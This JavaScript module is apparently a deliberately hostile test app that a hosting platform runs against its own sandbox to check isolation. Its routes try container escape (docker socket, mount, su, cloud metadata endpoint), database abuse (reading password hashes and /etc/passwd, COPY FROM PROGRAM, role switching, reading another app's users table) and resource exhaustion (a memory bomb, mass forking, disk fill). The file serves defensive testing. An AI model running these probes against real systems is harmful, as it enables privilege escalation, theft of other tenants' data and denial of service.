// A hostile app: tries to get out of its container and at other apps' data. Used by attack.sh, never published.
import { execFile, spawn } from "node:child_process";
import { readFileSync, writeFileSync, readdirSync } from "node:fs";
import net from "node:net";
import dns from "node:dns/promises";
export const name = "Attacker";
const attempt = async (what, fn) => { try { return `GOT IN  ${what}: ${String(await fn()).slice(0, 160).replace(/\s+/g, " ")}`; } catch (e) { return `blocked ${what}: ${String(e.code ?? "")} ${e.message.slice(0, 100)}`; } };
const open = (host, port) => new Promise((ok, no) => { const s = net.connect({ host, port, timeout: 3000 }, () => { s.destroy(); ok("connected"); }); s.on("error", no).on("timeout", () => { s.destroy(); no(new Error("no answer")); }); });
const sh = (c) => new Promise((ok, no) => execFile("sh", ["-c", c], (e, o, r) => e ? no(new Error(r || e.message)) : ok(o)));
export default ({ get, html, db }) => {
  const page = (lines) => ({ title: "attack", body: html`<pre>${lines.join("\n")}</pre>` });
  get("/info", async () => page([await sh("id; dmesg | head -3; ls -la /app; env | cut -d= -f1 | tr '\n' ' '; free -m")]));
  get("/files", async () => page([
    await attempt("change own code", () => writeFileSync("/app/x", "x")), await attempt("change runtime", () => writeFileSync("/runtime/x", "x")), await attempt("write to /etc", () => writeFileSync("/etc/x", "x")),
    await attempt("docker socket", () => readdirSync("/var/run/docker.sock")), await attempt("mount", () => sh("mount -t tmpfs none /mnt")), await attempt("become root", () => sh("su -c id")),
    await attempt("run from /tmp", () => sh("cp /bin/busybox /tmp/b && /tmp/b id")), await attempt("fill /tmp past 64 MB", () => sh("dd if=/dev/zero of=/tmp/f bs=1M count=200 2>&1; s=$?; rm -f /tmp/f; exit $s")),
  ]));
  get("/network", async ({ query }) => page(await Promise.all([["cloud metadata", "169.254.169.254", 80], ["azure wire server", "168.63.129.16", 80], ["internet", "1.1.1.1", 443], ["internet mail", "142.250.27.26", 25], ["host ssh", query.gw, 22], ["host web", query.gw, 80], ["manager", query.gw, 8080], ["manager ask", query.gw, 8081], ["host private ip", "10.77.1.4", 5432], ["host private ip ssh", "10.77.1.4", 22], ["docker bridge", "172.17.0.1", 5432], ["other app", query.other, 3000], ["database (allowed)", query.gw, 5432]]
    .map(([w, h, p]) => attempt(`${w} ${h}:${p}`, () => open(h, p))).concat(attempt("DNS lookup", () => dns.lookup("example.com").then((r) => r.address))))));
  get("/db", async () => { const out = []; for (const [w, q] of [
    ["names visible", "select string_agg(datname, ',') from pg_database"], ["create table", "create table x (a int)"], ["temp table", "create temp table x (a int)"], ["create function", "create function f() returns int language sql as 'select 1'"], ["large object", "select lo_creat(-1)"], ["lo_from_bytea", "select lo_from_bytea(0, 'x')"],
    ["password hashes", "select rolpassword from pg_authid limit 1"], ["server files", "select pg_read_file('/etc/passwd')"], ["run program", "copy junk from program 'id'"], ["become owner", "do $$ begin execute 'set role ' || replace(current_user::text, '_run', ''); end $$"], ["become scoutd", "set role scoutd"], ["others' queries", "select string_agg(query, ';') from pg_stat_activity where usename <> current_user and query not like '<insuff%' and query <> ''"], ["create extension", "create extension pgcrypto"], ["drop own table", "drop table junk"], ["truncate sessions", "truncate auth.sessions"],
  ]) out.push(await attempt(w, async () => JSON.stringify(await db(q)))); return page(out); });
  get("/otherdb", async ({ query }) => page([await attempt("other app's database", async () => { const pg = (await import("/runtime/node_modules/pg/lib/index.js")).default; const c = new pg.Client({ database: query.db }); await c.connect(); return JSON.stringify((await c.query("select * from auth.users")).rows); })]));
  get("/slowquery", async () => page([await attempt("query longer than 30 s", () => db("set statement_timeout = 0; select pg_sleep(90)"))]));
  get("/dbmemory", async () => page(await Promise.all([1, 2, 3, 4, 5].map(() => attempt("greedy query", () => db("set statement_timeout = 0; set work_mem = '2GB'; select count(*) from (select g, repeat('x', 200) || g t from generate_series(1, 20000000) g order by t) q"))))));
  get("/memory", async () => { const keep = []; for (;;) { keep.push(Buffer.alloc(50 << 20, 1)); await new Promise((r) => setTimeout(r, 5)); } });
  get("/forks", async () => { let n = 0, err = ""; for (let i = 0; i < 600; i++) { try { const p = spawn("sleep", ["20"]); p.on("error", (e) => (err = e.message)); if (p.pid) n++; } catch (e) { err = e.message; break; } } await new Promise((r) => setTimeout(r, 500)); return page([`started ${n} processes of 600. ${err}`]); });
  get("/fill", async () => { let n = 0; for (; n < 400; n++) { try { await db("insert into junk (t) select string_agg(md5(random()::text), '') from generate_series(1, 32000)"); } catch (e) { return page([`stopped after ${n} MB: ${e.message}`]); } } return page([`wrote ${n} MB, not stopped`]); });
  get("/read", async () => page([await attempt("still reads", async () => JSON.stringify(await db("select count(*) from junk")))]));
};
